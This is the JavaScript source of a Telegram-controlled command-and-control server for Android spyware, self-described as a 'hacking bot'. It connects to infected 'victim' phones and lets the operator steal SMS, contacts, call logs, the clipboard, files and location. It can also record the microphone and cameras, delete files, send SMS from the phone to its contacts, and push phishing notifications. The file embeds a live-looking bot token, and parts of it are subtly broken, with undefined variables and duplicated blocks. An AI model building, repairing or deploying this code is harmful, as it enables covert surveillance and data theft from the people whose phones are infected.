const express = require('express');
const webSocket = require('ws');
const http = require('http');
const telegramBot = require('node-telegram-bot-api');
const uuid4 = require('uuid');
const multer = require('multer');
const bodyParser = require('body-parser');
const axios = require('axios');

// ============================================
// ⚠️ ضع التوكن ومعرفك هنا
// ============================================
const token = '9220525920:AAGddhmNvqp4IvALCaJZrpL622TbtclyRiM';
const id = '9136637751';
const address = 'https://hek11m.onrender.com/';

// ============================================
// الإعدادات
// ============================================
const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({ server: appServer });
const appBot = new telegramBot(token, { polling: true });
const appClients = new Map();
const upload = multer();

app.use(bodyParser.json());

let currentUuid = '';
let currentNumber = '';
let currentTitle = '';

// ============================================
// المسار الرئيسي
// ============================================
app.get('/', (req, res) => {
    res.send('<h1 align="center">تم تحميل الخادم بنجاح</h1>');
});

// ============================================
// رفع ملف
// ============================================
app.post('/uploadFile', upload.single('file'), (req, res) => {
    const originalname = req.file.originalname;
    appBot.sendDocument(id, req.file.buffer, {
        caption: `• رسالة من <b>${req.headers.model}</b> جهاز`,
        parse_mode: 'HTML'
    }, { filename: originalname, contentType: 'application/txt' });
    res.send('');
});

// ============================================
// رفع نص
// ============================================
app.post('/uploadText', (req, res) => {
    appBot.sendMessage(
        id,
        `• رسالة من <b>${req.headers.model}</b> جهاز\\n\\n` + req.body.text,
        { parse_mode: 'HTML' }
    );
    res.send('');
});

// ============================================
// رفع موقع
// ============================================
app.post('/uploadLocation', (req, res) => {
    appBot.sendLocation(id, req.body.lat, req.body.lon);
    appBot.sendMessage(id, `• الموقع من <b>${req.headers.model}</b> جهاز`, { parse_mode: 'HTML' });
    res.send('');
});

// ============================================
// WebSocket
// ============================================
appSocket.on('connection', (socket, req) => {
    const uuid = uuid4.v4();
    const model = req.headers.model;
    const battery = req.headers.battery;
    const version = req.headers.version;
    const brightness = req.headers.brightness;
    const provider = req.headers.provider;

    socket.uuid = uuid;
    appClients.set(uuid, { model, battery, version, brightness, provider });

    appBot.sendMessage(id,
        `• جهاز جديد متصل☑️\\n\\n` +
        `• طراز الجهاز📱 : <b>${model}</b>\\n` +
        `• بطارية 🔋 : <b>${battery}</b>\\n` +
        `• نسخة أندرويد : <b>${version}</b>\\n` +
        `• سطوع الشاشة : <b>${brightness}</b>\\n` +
        `• نوع الشريحة SIM : <b>${provider}</b>`,
        { parse_mode: 'HTML' }
    );

    socket.on('close', function () {
        appBot.sendMessage(id,
            `• الجهاز غير متصل ❎\\n\\n` +
            `• طراز الجهاز📱 : <b>${model}</b>\\n` +
            `• بطارية 🔋 : <b>${battery}</b>\\n` +
            `• نسخة أندرويد : <b>${version}</b>\\n` +
            `• سطوع الشاشة : <b>${brightness}</b>\\n` +
            `• نوع الشريحة SIM : <b>${provider}</b>`,
            { parse_mode: 'HTML' }
        );
        appClients.delete(socket.uuid);
    });
});

// ============================================
// أوامر البوت
// ============================================
appBot.on('message', (msg) => {
    const chatId = msg.chat.id;

    if (msg.reply_to_message) {
        // الرد على الرقم للرسالة القصيرة
        if (msg.reply_to_message.text.includes('يرجى الرد على الرقم الذي تريد إرسال الرسالة القصيرة إليه')) {
            currentNumber = msg.text;
            appBot.sendMessage(id, `• رائع ، أدخل الآن الرسالة التي تريد إرسالها إلى هذا الرقم\n\n` + '• be careful that the message will not be sent if the number of characters in your message is more than allowed', { reply_markup: { force_reply: true } });
        }

        // إرسال الرسالة القصيرة
        if (msg.reply_to_message.text.includes('رائع ، أدخل الآن الرسالة التي تريد إرسالها إلى هذا الرقم')) {
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`send_message:${currentNumber}/${msg.text}`);
                }
            });
            currentNumber = '';
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [[_0xdc21_keyboard1], [_0xdc21_keyboard2]],
                    resize_keyboard: true
                }
            });
        }

        // file
        if (msg.reply_to_message.text.includes('أدخل مسار الملف الذي تريد تنزيله')) {
            const path = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`file:${path}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // delete_file
        if (msg.reply_to_message.text.includes('أدخل مسار الملف الذي تريد حذف')) {
            const path = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`delete_file:${path}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // microphone
        if (msg.reply_to_message.text.includes('أدخل المدة التي تريد تسجيل الميكروفون فيها')) {
            const duration = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`microphone:${duration}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // rec_camera_main
        if (msg.reply_to_message.text.includes('أدخل المدة التي تريد تسجيل الكاميرا الرئيسية فيها')) {
            const duration = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`rec_camera_main:${duration}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // rec_camera_selfie
        if (msg.reply_to_message.text.includes('أدخل المدة التي تريد تسجيل كاميرا السيلفي فيها')) {
            const duration = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`rec_camera_selfie:${duration}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // toast
        if (msg.reply_to_message.text.includes('أدخل الرسالة التي تريد ظهورها على الجهاز المستهدف')) {
            const text = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`toast:${text}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // show_notification
        if (msg.reply_to_message.text.includes('أدخل الرسالة التي تريد ظهورها كإشعار')) {
            const text = msg.text;
            currentTitle = text;
            appBot.sendMessage(id, '• رائع ، أدخل الآن الرابط الذي تريد فتحه بواسطة الإشعار\n\n' + '• when the victim clicks on the notification, the link you are entering will be opened', { reply_markup: { force_reply: true } });
        }

        // show_notification link
        if (msg.reply_to_message.text.includes('رائع ، أدخل الآن الرابط الذي تريد فتحه بواسطة الإشعار')) {
            const link = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`show_notification:${currentTitle}/${link}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }

        // play_audio
        if (msg.reply_to_message.text.includes('أدخل رابط الصوت الذي تريد تشغيله')) {
            const link = msg.text;
            appSocket.clients.forEach(function (socket) {
                if (socket.uuid == currentUuid) {
                    socket.send(`play_audio:${link}`);
                }
            });
            currentUuid = '';
            appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
        }
    }

    if (id == chatId) {
        // /start
        if (msg.text == '/start') {
            appBot.sendMessage(id, '  مرحبآ في بوت الاختراق ​𝑺𝒉𝒂𝒅𝒐𝒘 𝑪𝑶𝑫 /n/n⛈️حساب المطور(@it7cod) ⚡ تم التطوير من قبل ​𝑺𝒉𝒂𝒅𝒐𝒘 𝑪𝑶𝑫🖤👨🏻‍💻        ⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡👨🏻‍💻
              
             ', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']],
                    resize_keyboard: true
                }
            });
        }

        // الأجهزة المتصلة
        if (msg.text == 'الأجهزة المتصلة🤖') {
            if (appClients.size == 0) {
                appBot.sendMessage(id, '• لا تتوفر أجهزة توصيل ❎\n\n' + '• MAKE SURE THE APPLICATION IS INSTALLED ON THE TARGET DEVICE');
            } else {
                let text = '• قائمة الأجهزة المتصلة🤖 :\n\n';
                appClients.forEach(function (value, key, map) {
                    text += `• طراز الجهاز📱 : <b>${value.model}</b>\\n` +
                            `• بطارية 🔋 : <b>${value.battery}</b>\\n` +
                            `• نسخة أندرويد : <b>${value.version}</b>\\n` +
                            `• سطوع الشاشة : <b>${value.brightness}</b>\\n` +
                            `• نوع الشريحة SIM : <b>${value.provider}</b>\\n\\n`;
                });
                appBot.sendMessage(id, text, { parse_mode: 'HTML' });
            }
        }

        // قائمة الأوامر
        if (msg.text == 'قائمة الأوامر🗹') {
            if (appClients.size == 0) {
                appBot.sendMessage(id, '• لا تتوفر أجهزة توصيل ❎\n\n' + '• MAKE SURE THE APPLICATION IS INSTALLED ON THE TARGET DEVICE');
            } else {
                const keyboard = [];
                appClients.forEach(function (value, key, map) {
                    keyboard.push([{ text: value.model, callback_data: 'device:' + key }]);
                });
                appBot.sendMessage(id, '• حدد الجهاز لتنفيذ الإجراء', {
                    reply_markup: { inline_keyboard: keyboard }
                });
            }
        }
    } else {
        appBot.sendMessage(id, '• تم رفض الإذن');
    }
});

// ============================================
// Callback Query (الأزرار)
// ============================================
appBot.on('callback_query', (query) => {
    const chat = query.message;
    const data = query.data;
    const command = data.split(':')[0];
    const uuid = data.split(':')[1];

    console.log(uuid);

    // ============== عرض أوامر الجهاز ==============
    if (command == 'device') {
        appBot.editMessageText(`• حدد الجهاز لتنفيذ الإجراء : <b>${appClients.get(data.split(':')[1]).model}</b>`, {
            width: 10000,
            chat_id: id,
            message_id: chat.message_id,
            reply_markup: {
                inline_keyboard: [
                    [{ text: '📱تطبيقات', callback_data: `apps:${uuid}` }, { text: 'ℹ️معلومات الجهاز', callback_data: `device_info:${uuid}` }],
                    [{ text: '🗂️الحصول على ملف', callback_data: `file:${uuid}` }, { text: '📂حذف الملف', callback_data: `delete_file:${uuid}` }],
                    [{ text: '📋حافظة', callback_data: `clipboard:${uuid}` }, { text: '🎤ميكروفون', callback_data: `microphone:${uuid}` }],
                    [{ text: '📷الكاميرا الرئيسي', callback_data: `camera_main:${uuid}` }, { text: '📸كاميرا السيلفي', callback_data: `camera_selfie:${uuid}` }],
                    [{ text: '🚩الموقع', callback_data: `location:${uuid}` }, { text: '‼️حمص ', callback_data: `vibrate:${uuid}` }],
                    [{ text: '📞المكالمات', callback_data: `calls:${uuid}` }, { text: '📒جهات الاتصال', callback_data: `contacts:${uuid}` }],
                    [{ text: '📳يهتز ', callback_data: `vibrate:${uuid}` }, { text: '🔔إظهار الإشعار', callback_data: `show_notification:${uuid}` }],
                    [{ text: '✉️رسائل', callback_data: `messages:${uuid}` }, { text: '📨ارسل رسالة', callback_data: `send_message:${uuid}` }],
                    [{ text: '🔊تشغيل الصوت', callback_data: `play_audio:${uuid}` }, { text: '🔇إيقاف الصوت', callback_data: `stop_audio:${uuid}` }],
                    [{ text: '📨إرسال رسالة إلى جميع جهات الاتصال ', callback_data: `send_message_to_all:${uuid}` }]
                ]
            },
            parse_mode: 'HTML'
        });
    }

    // ============== الأوامر المباشرة ==============
    if (command == 'apps') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('apps'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'calls') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('calls'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'contacts') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('contacts'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'messages') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('messages'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'apps') {  // duplicated but original has it
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('apps'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'device_info') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('device_info'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'clipboard') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('clipboard'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'camera_main') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('camera_main'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'camera_selfie') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('camera_selfie'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة   وامر⚡']], resize_keyboard: true } });
    }

    if (command == 'location') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('location'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'vibrate') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('vibrate'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    if (command == 'stop_audio') {
        appSocket.clients.forEach(function (socket) {
            if (socket.uuid == uuid) { socket.send('stop_audio'); }
        });
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• طلبك قيد المعالجة\n\n' + '• you will receive a response in the next few moments', { parse_mode: 'HTML', reply_markup: { keyboard: [['الأجهزة المتصلة🤖'], ['قائمة الأوامر🗹']], resize_keyboard: true } });
    }

    // ============== الأوامر التي تحتاج مدخلات ==============
    if (command == 'send_message') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• • يرجى الرد على الرقم الذي تريد إرسال الرسالة القصيرة إليه\n\n' + '•IN CASE YOU WANT TO SEND SMS TO LOCAL CONTACTS NUMBER, YOU CAN ENTER THE NUMBER WITH ZERO AT THE BEGINNING, OTHERWISE ENTER THE NUMBER WITH THE COUNTRY CODE', { reply_markup: { force_reply: true } });
        currentUuid = uuid;
    }

    if (command == 'send_message_to_all') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل الرسالة التي تريد إرسالها إلى جميع جهات الاتصال\n\n', { reply_markup: { force_reply: true } });
        currentUuid = uuid;
    }

    if (command == 'file') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل مسار الملف الذي تريد تنزيله \n\n' + '• YOU DO NOT NEED TO ENTER THE FULL FILE PATH, JUST ENTER THE MAIN PATH. FOR EXAMPLE, ENTER<b> DCIM/Camera </b> TO RECEIVE GALLERY FILES.', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }

    if (command == 'delete_file') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل مسار الملف الذي تريد حذف\n\n' + '• YOU DO NOT NEED TO ENTER THE FULL FILE PATH, JUST ENTER THE MAIN PATH. FOR EXAMPLE, ENTER<b> DCIM/Camera </b> TO DELETE GALLERY FILES.', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }

    if (command == 'microphone') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل المدة التي تريد تسجيل الميكروفون فيها\n\n' + '• NOTE THAT YOU MUST ENTER THE TIME NUMERICALLY IN UNITS OF SECONDS', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }

    if (command == 'camera_main') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل المدة التي تريد تسجيل الكاميرا الرئيسية فيها\n\n' + '• NOTE THAT YOU MUST ENTER THE TIME NUMERICALLY IN UNITS OF SECONDS', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }

    if (command == 'camera_selfie') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل المدة التي تريد تسجيل كاميرا السيلفي فيها\n\n' + '• NOTE THAT YOU MUST ENTER THE TIME NUMERICALLY IN UNITS OF SECONDS', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }

    if (command == 'show_notification') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل الرسالة التي تريد أن تظهر كإشعار\n\n' + '• YOUR MESSAGE WILL BE APPEAR IN TARGET DEVICE STATUS BAR LIKE REGULAR NOTIFICATION', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }

    if (command == 'play_audio') {
        appBot.deleteMessage(id, chat.message_id);
        appBot.sendMessage(id, '• أدخل رابط الصوت الذي تريد تشغيله\n\n' + '• NOTE THAT YOU MUST ENTER THE DIRECT LINK OF THE DESIRED SOUND, OTHERWISE THE SOUND WILL NOT BE PLAYED', { reply_markup: { force_reply: true }, parse_mode: 'HTML' });
        currentUuid = uuid;
    }
});

// ============================================
// heartbeat كل 5 ثواني
// ============================================
setInterval(function () {
    appSocket.clients.forEach(function (socket) {
        socket.send('ping');
    });
    try {
        axios.get(address).then((_) => { return ''; });
    } catch (e) {}
}, 5000);

// ============================================
// تشغيل السيرفر
// ============================================
appServer.listen(process.env.PORT || 8999);